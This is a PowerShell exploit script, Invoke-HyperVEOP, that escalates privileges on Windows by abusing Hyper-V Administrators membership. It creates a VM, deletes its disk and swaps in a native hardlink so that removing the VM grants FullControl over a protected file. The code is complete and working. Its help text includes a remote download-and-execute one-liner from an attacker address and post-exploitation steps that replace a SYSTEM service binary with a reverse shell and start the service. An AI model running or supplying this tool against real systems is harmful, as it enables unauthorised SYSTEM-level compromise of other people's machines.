function Invoke-HyperVEOP {
<#
.SYNOPSIS
    Exploits Hyper-V Administrator group membership to gain FullControl over a target file via hardlink abuse.

.DESCRIPTION
    Invoke-HyperVEOP leverages the Hyper-V Administrator privilege to create a VM, delete its VHD disk,
    and replace it with a hardlink pointing to a target file. When Hyper-V processes the VM deletion,
    it grants the current user FullControl over the hardlinked target file, effectively allowing
    privilege escalation by overwriting protected binaries (e.g., service executables).

    Original research by @decoder_it & @padovah4ck.
    Reference: https://github.com/decoder-it/Hyper-V-admin-EOP

.PARAMETER TargetFile
    The full path to the file you want to gain FullControl over.
    Typically a service binary running as SYSTEM (e.g., Mozilla Maintenance Service).

.PARAMETER VMName
    The name to use for the temporary Hyper-V VM created during exploitation.
    The VM is automatically removed after the exploit completes.

.EXAMPLE
    Invoke-HyperVEOP -TargetFile "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe" -VMName "testEOP"

    Grants FullControl over the Mozilla Maintenance Service binary.

.EXAMPLE
    IEX(IWR -usebasicparsing http://10.10.14.4/Invoke-HyperVEOP.ps1)
    Invoke-HyperVEOP -TargetFile "C:\Windows\System32\spoolsv.exe" -VMName "pwn"

    Load remotely and exploit the Print Spooler service binary.

.NOTES
    Requirements:
        - Current user must be a member of the Hyper-V Administrators group
        - Hyper-V must be installed and enabled
        - At least one VM Switch must exist

    Post-Exploitation:
        After gaining FullControl, overwrite the target with a malicious binary:
            copy C:\tmp\revshell.exe "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"
        Then trigger execution by starting the service:
            Start-Service MozillaMaintenance

    Authors: @decoder_it & @padovah4ck (original research)
#>

    param(
        [Parameter(Mandatory=$True)]
        [String]$TargetFile,
        [Parameter(Mandatory=$True)]
        [String]$VMName
    )

    function Native-HardLink {
        [CmdletBinding()]
        param(
            [Parameter(Mandatory=$True)]
            [String]$Link,
            [Parameter(Mandatory=$True)]
            [String]$Target
        )

        try {
            [NtHardLink] | Out-Null
        } catch {
            Add-Type -TypeDefinition @"
            using System;
            using System.Diagnostics;
            using System.Runtime.InteropServices;
            using System.Security.Principal;

            [StructLayout(LayoutKind.Sequential)]
            public struct OBJECT_ATTRIBUTES {
                public Int32 Length;
                public IntPtr RootDirectory;
                public IntPtr ObjectName;
                public UInt32 Attributes;
                public IntPtr SecurityDescriptor;
                public IntPtr SecurityQualityOfService;
            }

            [StructLayout(LayoutKind.Sequential)]
            public struct IO_STATUS_BLOCK {
                public IntPtr Status;
                public IntPtr Information;
            }

            [StructLayout(LayoutKind.Sequential)]
            public struct UNICODE_STRING {
                public UInt16 Length;
                public UInt16 MaximumLength;
                public IntPtr Buffer;
            }

            [StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]
            public struct FILE_LINK_INFORMATION {
                [MarshalAs(UnmanagedType.U1)]
                public bool ReplaceIfExists;
                public IntPtr RootDirectory;
                public UInt32 FileNameLength;
                [MarshalAs(UnmanagedType.ByValTStr,SizeConst=260)]
                public String FileName;
            }

            public static class NtHardLink {
                [DllImport("kernel32.dll", CharSet=CharSet.Ansi)]
                public static extern UInt32 GetFullPathName(
                    String lpFileName, UInt32 nBufferLength,
                    System.Text.StringBuilder lpBuffer, ref IntPtr FnPortionAddress);

                [DllImport("kernel32.dll")]
                public static extern bool CloseHandle(IntPtr hObject);

                [DllImport("ntdll.dll")]
                public static extern UInt32 NtOpenFile(
                    ref IntPtr FileHandle, UInt32 DesiredAccess,
                    ref OBJECT_ATTRIBUTES ObjAttr, ref IO_STATUS_BLOCK IoStatusBlock,
                    UInt32 ShareAccess, UInt32 OpenOptions);

                [DllImport("ntdll.dll")]
                public static extern UInt32 NtSetInformationFile(
                    IntPtr FileHandle, ref IO_STATUS_BLOCK IoStatusBlock,
                    IntPtr FileInformation, UInt32 Length, UInt32 FileInformationClass);
            }
"@
        }

        function Emit-UNICODE_STRING {
            param([String]$Data)
            $UnicodeObject = New-Object UNICODE_STRING
            $UnicodeObject_Buffer = $Data
            [UInt16]$UnicodeObject.Length = $UnicodeObject_Buffer.Length * 2
            [UInt16]$UnicodeObject.MaximumLength = $UnicodeObject.Length + 1
            [IntPtr]$UnicodeObject.Buffer = [System.Runtime.InteropServices.Marshal]::StringToHGlobalUni($UnicodeObject_Buffer)
            [IntPtr]$InMemoryStruct = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(16)
            [System.Runtime.InteropServices.Marshal]::StructureToPtr($UnicodeObject, $InMemoryStruct, $true)
            $InMemoryStruct
        }

        function Get-FullPathName {
            param([String]$Path)
            $lpBuffer = New-Object -TypeName System.Text.StringBuilder
            $FnPortionAddress = [IntPtr]::Zero
            $CallResult = [NtHardLink]::GetFullPathName($Path, 1, $lpBuffer, [ref]$FnPortionAddress)
            if ($CallResult -ne 0) {
                $lpBuffer.EnsureCapacity($CallResult) | Out-Null
                $CallResult = [NtHardLink]::GetFullPathName($Path, $lpBuffer.Capacity, $lpBuffer, [ref]$FnPortionAddress)
                $FullPath = "\??\" + $lpBuffer.ToString()
            } else { $FullPath = $false }
            $FullPath
        }

        function Get-NativeFileHandle {
            param([String]$Path)
            $FullPath = Get-FullPathName -Path $Path
            if ($FullPath) {
                if (![IO.File]::Exists($Path)) { Write-Verbose "[!] Invalid file path"; return $false }
            } else { Write-Verbose "[!] Failed to get full path"; return $false }
            [IntPtr]$hFile = [IntPtr]::Zero
            $ObjAttr = New-Object OBJECT_ATTRIBUTES
            $ObjAttr.Length = [System.Runtime.InteropServices.Marshal]::SizeOf($ObjAttr)
            $ObjAttr.ObjectName = Emit-UNICODE_STRING -Data $FullPath
            $ObjAttr.Attributes = 0x40
            $IoStatusBlock = New-Object IO_STATUS_BLOCK
            $CallResult = [NtHardLink]::NtOpenFile([ref]$hFile, 0x02000000, [ref]$ObjAttr, [ref]$IoStatusBlock, 0x1, 0x0)
            if ($CallResult -eq 0) { $hFile } else { Write-Verbose "[!] Failed to get handle NTSTATUS($('{0:X}' -f $CallResult))"; $false }
        }

        function Create-NtHardLink {
            param([String]$Link, [String]$Target)
            $LinkFullPath = Get-FullPathName -Path $Link
            $LinkParent = [IO.Directory]::GetParent($Link).FullName
            if (![IO.Directory]::Exists($LinkParent)) { Write-Verbose "[!] Invalid link folder"; return $false }
            $FileLinkInformation = New-Object FILE_LINK_INFORMATION
            $FileLinkInformation.ReplaceIfExists = $true
            $FileLinkInformation.FileName = $LinkFullPath
            $FileLinkInformation.RootDirectory = [IntPtr]::Zero
            $FileLinkInformation.FileNameLength = $LinkFullPath.Length * 2
            $FileLinkInformationLen = [System.Runtime.InteropServices.Marshal]::SizeOf($FileLinkInformation)
            $pFileLinkInformation = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($FileLinkInformationLen)
            [System.Runtime.InteropServices.Marshal]::StructureToPtr($FileLinkInformation, $pFileLinkInformation, $true)
            $IoStatusBlock = New-Object IO_STATUS_BLOCK
            $hTarget = Get-NativeFileHandle -Path $Target
            if (!$hTarget) { return $false }
            $CallResult = [NtHardLink]::NtSetInformationFile($hTarget, [ref]$IoStatusBlock, $pFileLinkInformation, $FileLinkInformationLen, 0xB)
            if ($CallResult -eq 0) { $true } else { Write-Verbose "[!] Failed to create hardlink NTSTATUS($('{0:X}' -f $CallResult))" }
            [NtHardLink]::CloseHandle($hTarget) | Out-Null
        }

        Create-NtHardLink -Link $Link -Target $Target
    }

    $user = $env:UserName
    $mypath = "c:\users\$user\documents\"
    $NewVHDPath = $mypath + $VMName + ".vhdx"

    Write-Host "[+] Path: $mypath"
    Write-Host "[+] Target: $TargetFile"
    Write-Host "[+] VHD Disk: $NewVHDPath"

    Write-Host "[+] Removing existing disk..."
    Remove-Item -Force -Path $NewVHDPath -ErrorAction Ignore

    Write-Host "[+] Creating VM..."
    $a = (Get-VMSwitch)
    $VM = @{
        Name               = $VMName
        MemoryStartupBytes = 2147483648
        Generation         = 2
        NewVHDPath         = $NewVHDPath
        NewVHDSizeBytes    = 53687091200
        BootDevice         = "VHD"
        Path               = $mypath
        SwitchName         = $a[0].Name
    }
    New-VM @VM | Out-Null

    Write-Host "[+] Removing disk..."
    Remove-Item -Force $NewVHDPath

    Write-Host "[+] Creating hardlink: $NewVHDPath -> $TargetFile"
    Native-HardLink $NewVHDPath $TargetFile

    Write-Host "[+] Removing VM..."
    Remove-VM -Force -Name $VMName

    Write-Host "[+] New perms on target:"
    Get-Acl $TargetFile | fl
}
